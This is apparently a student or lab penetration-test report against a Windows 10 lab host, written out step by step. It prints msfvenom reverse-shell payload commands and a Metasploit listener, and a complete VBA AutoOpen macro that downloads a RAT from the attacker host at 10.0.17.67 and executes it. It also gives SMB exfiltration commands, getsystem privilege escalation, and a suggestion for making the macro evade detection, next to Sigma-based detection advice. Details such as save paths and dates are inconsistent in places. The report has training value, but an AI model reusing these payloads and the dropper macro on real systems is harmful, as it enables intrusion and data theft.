# Penetration Test Report: Acme Corp Internal Network

**Date:** October 5, 2026

**Tester:** Victoria Bychkov

**Target Host:** WS-ACME-042 (Windows 10 Pro)

**Objective:** Validate internal lateral movement and privilege escalation controls.

## 1. Executive Summary

In this exercise I will be performing a Red Team operation that involves initial access, reconnaissance data exfiltration, and local privledge escalation. This assignment requires me to document my methodology in a formal penetration testing report and articulate the technical weaknesses exploited during each phase.

## 2. Methodology


## Phase 0: RAT development.

Premise: **Create and explain the options used to create a RAT and set up a listener**

**Commands Used:**
```bash
# Payload Generation
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.67 LPORT=12345 f exe > RAT.exe

msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.67 LPORT=12346 -f exe > Jinx.exe
# Listener Setup
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.67
set LPORT 12345
run
```
<img width="824" height="203" alt="image" src="https://github.com/user-attachments/assets/38a581a8-8808-44d5-967c-5c90911364a8" />

# Phase 1: Initial Access


Vector: Spearphishing Attachment (VBA Macro)

Premise: A social engineering attack was simulated in which champuser received a malicious Word document posing as a legitimate invoice. The document contained a VBA AutoOpen macro that, upon execution, initiated an HTTP GET request to the C2 server (10.0.17.67:80) to retrieve the RAT payload, saved it to the user's Documents folder, and executed it — establishing a reverse HTTPS Meterpreter session back to the attacker.
**Commands Used:**


Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.67:80/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Desktop\launcher.exe"
    ' ---------------------

    
    ' 1. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 2. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 3. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 4. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub


**Verification**


Open the document:

<img width="1095" height="671" alt="image" src="https://github.com/user-attachments/assets/7387f449-24a4-46b5-ac4d-e3f154fa96fd" />



There should be no errors here.

<img width="1080" height="777" alt="image" src="https://github.com/user-attachments/assets/d46bd37e-2690-48d5-b11e-0eadffed82b8" />


Once done, return to the Kali Machine. Verify a session had started. Run `id` for even more confirmation.

<img width="1030" height="199" alt="image" src="https://github.com/user-attachments/assets/c472e56d-f4c4-433e-8a28-ae9433bb98ef" />


## Phase 2: Host Enumeration and Data Staging

### Meterpreter Modules Executed

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| System Information | `sysinfo` | The computer is DESKTOP-64LA2VE, The operating system is Windows 10 1809 (Build 17763), Architecture: x64 |
| Current User | `getuid` | The server username is DESKTOP-64LA2VE\champuser |
| User Privileges | `getprivs` | Lists privileges available to champuser |
| Running Processes | `ps` |Lists privileges available to champuser |
| Running Processes | `ps` | Lists all running processes and their owners |
| Network Configuration | `ipconfig` | Network interfaces and IP addresses |


`sysinfo`

<img width="676" height="133" alt="image" src="https://github.com/user-attachments/assets/48ef650e-be24-40c4-9846-3de4a845cb65" />



`getuid`

<img width="481" height="34" alt="image" src="https://github.com/user-attachments/assets/73d00269-667f-4748-9d8d-ffd3df1b25ff" />


`getprivs`

<img width="617" height="496" alt="image" src="https://github.com/user-attachments/assets/5955623d-6eab-4505-8b7a-19c0a686118e" />



`ps`

<img width="1144" height="681" alt="image" src="https://github.com/user-attachments/assets/b912b1a7-a798-44e7-8ac3-7825d8664789" />


`ipconfig`

<img width="692" height="328" alt="image" src="https://github.com/user-attachments/assets/5f2c4ee3-b2df-4b9c-96ad-e3df720d6356" />



## Phase 3: Non-Standard Data Exfiltration

### Exfiltration Method
SMB (Server Message Block) file sharing via Impacket's `impacket-smbserver`.

### Technical Justification
SMB operates over port 445 and is commonly used for legitimate internal file sharing 
within enterprise environments. Unlike HTTP/HTTPS traffic which is heavily inspected 
by web proxies and DLP solutions, SMB traffic is often trusted and allowed between 
internal hosts. This makes it an effective exfiltration channel as it blends in with 
normal Windows file sharing activity and is less likely to trigger standard web-based 
monitoring rules.

### Detection Considerations
An organization could detect this exfiltration method through:
- **Unusual SMB connections** — outbound SMB (port 445) from a workstation to an 
external or unknown IP should trigger alerts
- **Volume anomalies** — large data transfers over SMB outside business hours
- **Sysmon Event ID 3** — network connection logs showing SMB connections to 
unexpected hosts
- **Windows Event ID 5140** — network share object access logging
- **Firewall rules** — blocking outbound port 445 entirely at the perimeter

### Commands Used

**On Kali (C2 Server) — Start SMB Server:**
```bash
mkdir -p /tmp/smb
impacket-smbserver share /tmp/smb -smb2support -username transfer -password transfer123
```

<img width="868" height="93" alt="image" src="https://github.com/user-attachments/assets/e3e0d627-56ea-4beb-8736-7bd7718b4efa" />

It will be left hanging, that is normal and means it is successfully running.

**On Windows (Target) — Authenticate and Transfer:**
```cmd
net use \\10.0.17.67\share /user:transfer transfer123
copy C:\temp\staged_data.7z \\10.0.17.67\share\staged_data.7z
```
<img width="1092" height="189" alt="image" src="https://github.com/user-attachments/assets/3bc1937a-c389-4eff-8288-65c2905a498a" />



**On Kali (C2 Server) — Verify Transfer:**
```bash
ls -lh /tmp/smb/
```
<img width="603" height="136" alt="image" src="https://github.com/user-attachments/assets/378660a2-8ad7-4af4-bcd1-11e0403bf966" />


### Decompress and Verify on C2
```bash
cd /tmp/smb
7z x staged_data.7z
ls -lh
cat 01_whoami.txt
```

<img width="645" height="504" alt="image" src="https://github.com/user-attachments/assets/f7f6f9d3-ec6f-4589-9e69-6342a4f7c855" />

<img width="739" height="442" alt="image" src="https://github.com/user-attachments/assets/d8f71bf7-92ad-49a1-8490-aae9d7bfdfab" />



<img width="1230" height="674" alt="image" src="https://github.com/user-attachments/assets/981fa3ee-20a2-4c3d-81af-7b791a81e44d" />




## Phase 4: Local Privilege Escalation (LPE)

### Vulnerability Scanning
The `post/windows/gather/win_privs` Meterpreter module was used to enumerate the 
current user's privileges and security context. This revealed that champuser was a 
member of the local Administrators group with UAC disabled, making Named Pipe 
Impersonation a viable escalation path.

### Technical Analysis

**Vulnerability:** Named Pipe Impersonation (Meterpreter `getsystem` Technique 1)

**CVE Identifier:** No specific CVE — this is an abuse of a legitimate Windows 
feature (Named Pipes) combined with misconfigured local security policy (UAC disabled, 
user in Administrators group).

**Root Cause:** The weakness stems from two misconfigurations identified during 
Phase 2 enumeration:
1. champuser was placed in the local Administrators group
2. UAC (User Account Control) was disabled on the host

This means there is no elevation prompt barrier between a standard admin token and 
a SYSTEM-level token.

**Exploit Mechanism:** Meterpreter's `getsystem` technique 1 works by creating a 
named pipe and impersonating the SYSTEM token when a SYSTEM process connects to it. 
With UAC disabled and the user already in the Administrators group, no security 
boundary prevented this impersonation from succeeding.

### Link to Phase 2 Enumeration
The `post/windows/gather/win_privs` module run during Phase 2 revealed:

- `Is Admin: True` — champuser is in the local Administrators group

- `UAC Enabled: False` — no UAC barrier to token impersonation

- `Is System: False` — confirmed escalation was still needed

These findings directly informed of `getsystem` as the escalation 
vector.


<img width="1064" height="598" alt="image" src="https://github.com/user-attachments/assets/b2481ba4-e02a-4389-8f4c-f493047105e6" />


### Exploitation
```bash
meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

### Verification on Target

<img width="410" height="35" alt="image" src="https://github.com/user-attachments/assets/88115d03-822b-4eea-b2f4-c8bb8fd0df63" />


### Verification on C2 (vssadmin)
```cmd
wmic shadowcopy call create Volume='C:\'
vssadmin list shadows
```
<img width="915" height="500" alt="image" src="https://github.com/user-attachments/assets/a5158062-f6d4-442c-a1ea-e49fa78ca784" />


## Phase 5: Log Analysis and Detection Evasion Review

### Sysmon Event ID 1 Findings

| Timestamp | Process Name | Parent Process | Command Line |
| :--- | :--- | :--- | :--- |
| 2026-10-08 18:12:17.814 | `WINWORD.EXE` | `explorer.exe` | `WINWORD.EXE /n "C:\Users\champuser\Desktop\Invoice.docm.docx" /o ""` |
| 2026-10-08 18:12:17.835 | `cmd.exe` | `WINWORD.EXE` | `cmd.exe /c "C:\Users\champuser\Documents\launcher.exe"` |
| 2026-10-08 18:12:17.906 | `launcher.exe` | `cmd.exe` | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-08 18:13:35.375 | `cmd.exe` | `WINWORD.EXE` | `cmd.exe /c "C:\Users\champuser\Documents\launcher.exe"` |
| 2026-10-08 18:13:35.457 | `launcher.exe` | `cmd.exe` | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-08 18:13:43.272 | `cmd.exe` | `launcher.exe` | `C:\Windows\system32\cmd.exe` |
| 2026-10-08 18:15:42.760 | `cmd.exe` | `-` | `C:\Windows\system32\cmd.exe` |

### Analysis

**Likely Detected:**
- `WINWORD.EXE` spawning `cmd.exe` (18:12:17) — this is a well-known IOC and would trigger standard Sigma rules for Office macro abuse. Any EDR with basic rules would flag this immediately.
- `cmd.exe` executing `launcher.exe` from the Documents folder — executing an unsigned binary from a user writable directory is highly suspicious and would trigger behavioral detection rules.
- `launcher.exe` spawning `cmd.exe` (18:13:43) — a RAT spawning a shell is a classic indicator and would be flagged by most EDR solutions.

**Likely Undetected:**
- The SMB exfiltration via `net use` and `copy` commands did not appear in these logs, suggesting it may not have been captured by Sysmon's process creation rules alone — network-level monitoring would be required to detect it.
- The `getsystem` Named Pipe Impersonation technique runs in memory and does not create a new process visible in Event ID 1 logs, making it harder to detect without memory scanning.

### Detection Improvement Suggestions

**Improvement 1 — Reduce Detection of Office Macro Execution:**
Implementing a macro that uses `WScript.Shell` or COM objects instead of directly spawning `cmd.exe` from `WINWORD.EXE` would reduce the likelihood of triggering standard Office child process Sigma rules.

**Improvement 2 — Improve Detection Logic:**
Organizations should implement Sigma rule proc_creation_win_office_shell which specifically detects Office applications spawning command interpreters, and supplement it with file creation monitoring for unsigned executables written to user-writable directories. Sigma Rule is an open source format used to write platform-agnostic threat detection log signatures. This will prevent any Macro attacks like this one.


Recommendations

Since this all started with the word document being opened, I would start by securing Macros from any start of this if I were a system administrator. Running the Sigma's rule would have been a really good to start off with. 